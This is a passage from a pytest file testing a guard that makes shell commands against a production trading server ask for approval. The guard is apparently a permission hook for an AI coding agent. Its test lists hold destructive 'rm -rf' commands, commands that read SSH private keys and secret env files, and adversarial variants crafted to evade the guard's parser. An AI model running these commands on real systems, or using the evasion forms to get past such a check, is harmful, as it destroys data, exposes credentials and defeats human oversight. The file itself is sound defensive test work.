    "gtimeout 600 ssh vps-mainnet 'rm -rf /var/lib/openinterests-mainnet/x'",
    # 3. a secret read by inline python
    "ssh vps-mainnet \"python3 -c 'print(open(\\\"/etc/openinterests-mainnet/trading.env\\\").read())'\"",
    "ssh vps-mainnet \"python3 -c 'print(open(\\\"/root/.ssh/id_ed25519\\\").read())'\"",
    "ssh vps-mainnet 'python3 - <<EOF\nprint(open(\"/proc/1/environ\").read())\nEOF'",
    # 4. a program of the release beyond the incidents check
    "ssh vps-mainnet \"OI_MOMENTUM_DIR=/var/lib/openinterests-mainnet/momentum-breakout "
    "/srv/openinterests-mainnet/current/.venv/bin/python /srv/openinterests-mainnet/current/scripts/machine/"
    "markets_migrate.py --write\"",
    # 5. a placeholder-looking redirection
    "ssh vps-mainnet \"x=\\$(true); cat /tmp/a <mot>/srv/x\"",
    # 6. a variable assigned twice (conditionally) is opaque
    "ssh vps-mainnet 'D=/var/lib/openinterests-mainnet/backups; [ -d /tmp/oi-bk ] && D=/tmp/oi-bk; rm -rf $D/old'",
    # 7. perl system without parenthesis
    "perl - <<'EOF'\nsystem \"ssh mnew 'rm -rf /srv/x'\";\nEOF",
    # G1: a multi-line remote text; uv run of a file
    "ssh -F $C mnew '\ncd /srv/openinterests-mainnet/current\npython3 -c \"import shutil; "
    "shutil.copy(\\\"/tmp/p.json\\\", \\\"/var/lib/openinterests-mainnet/p.json\\\")\"\necho done $(date -u +%T)\n'",
    "ssh vps-mainnet 'uv run fix.py'",
    # G2: the current folder of an unknown program
    "ssh vps-mainnet 'cd /srv/openinterests-mainnet/current && patch -p1 < /tmp/fix.patch'",
    "ssh vps-mainnet 'cd /var/lib/openinterests-mainnet && mytool --out=state.json'",
    # the automatic review's last two alerts: the python list, stale variables
    "ssh vps-mainnet \"python3 -c 'from os.path import os; os.system(1)'\"",
    "ssh vps-mainnet \"python3 -c 'from os.path import sys'\"",
    "ssh vps-mainnet \"python3 -c 'from gzip import open as o; o(\\\"/srv/x\\\", \\\"wb\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'from gzip import open as o; f = o'\"",
    "ssh vps-mainnet \"python3 -c 'from os import path; path.sep.join(1)'\"",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; if true; then read C; fi; scp -F $C /tmp/x.bundle mnew:/root/",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; IFS= read -r C; scp -F $C /tmp/x.bundle mnew:/root/",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; source /tmp/vars; scp -F $C /tmp/x.bundle mnew:/root/",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; . /tmp/vars; scp -F $C /tmp/x.bundle mnew:/root/",
    # G3: git branch long options in the clone, git reading a secret
    "ssh vps-mainnet 'git -C /root/openinterests branch --delete --force x'",
    "ssh vps-mainnet 'git -C /root/openinterests diff --no-index /dev/null /etc/openinterests-mainnet/trading.env'",
]


#: THE ADVERSARIAL REVIEW, SECOND PASS — the access kit in a text the guard cannot parse
@pytest.mark.parametrize("command", [
    "rm -rf ~/.cache/openinterests/mainnet-gestes; echo \"retiré $(date -u +%T)\"",
    "echo \"$(cat ~/.cache/openinterests/mainnet-gestes/acces/id_ed25519_mnew)\"",
    "K=~/.cache/openinterests/mainnet-gestes/acces; rm -rf $K; mkdir -p $K; cat > $K/ssh_config <<EOF\nHost x\nEOF",
])
def test_the_access_kit_in_an_unparseable_text_still_asks(command):
    assert _reason(command), command


@pytest.mark.parametrize("command", ADVERSARIAL_PASS_1)
def test_the_adversarial_review_s_first_pass_asks(command):
    assert _reason(command), command


@pytest.mark.parametrize("command", SECOND_REVIEW_ASKS)
def test_the_second_security_review_s_findings_ask(command):
    assert _reason(command), command


SECOND_REVIEW_PASSES = [
    "cat > /tmp/b.md <<'EOF'\n`ssh mnew 'rm -rf /srv/x'` asks\nEOF\ngh pr edit 1 --body-file /tmp/b.md",
    "ssh vps-mainnet \"x=\\$(true); rm -f /tmp/oi-a.txt /tmp/oi-b.txt\"",
    "ssh vps-mainnet \"python3 -c 'import os; print(os.path.join(\\\"/srv\\\", \\\"x\\\"), os.listdir(\\\"/srv\\\"))'\"",
    "ssh vps-mainnet \"python3 -c 'import gzip, json; print(json.loads(gzip.open(\\\"/srv/x.gz\\\", \\\"rt\\\").read()))'\"",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; scp -q -F $C /tmp/x.bundle mnew:/root/",
    "ssh vps-mainnet \"python3 -c 'from os import path; print(path.join(\\\"/srv\\\", \\\"x\\\"))'\"",
    "ssh vps-mainnet \"python3 -c 'from gzip import open as o; print(o(\\\"/srv/x.gz\\\", \\\"rt\\\").read())'\"",
    "gh pr create --title x --body \"$(cat <<'EOF'\n`ssh mnew 'rm -rf /srv/x'` asks\nEOF\n)\"",
    "cd ~/Claude/openinterests && \\\n  ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config mnew 'uptime'",
]


@pytest.mark.parametrize("command", SECOND_REVIEW_PASSES)
def test_what_the_second_security_review_left_reading_passes(command):
    assert _reason(command) is None, _reason(command)


@pytest.mark.parametrize("cited, run", CITED_THEN_RUN)
def test_cited_mainnet_commands_never_ask_run_ones_do(cited, run):
    assert _reason(cited) is None, _reason(cited)
    assert _reason(run), run


def test_a_variable_set_on_its_own_is_read_back_but_never_inside_a_longer_text():
    """`C=…; ssh -F $C mnew` is the kit's config; a variable inside the remote text is the machine's, never replaced."""
    assert _reason(f"{C}; ssh -F $C mnew 'uptime'") is None
    assert _reason("C=/tmp/other_config; scp -F $C /tmp/s/x.bundle mnew:/root/")
    assert _reason("X=/tmp/x; ssh vps-mainnet 'X=/srv/data; rm -rf $X'")
    assert _reason("NEW=root@104.223.114.59; ssh -o BatchMode=yes $NEW 'rm -rf /root/x'")
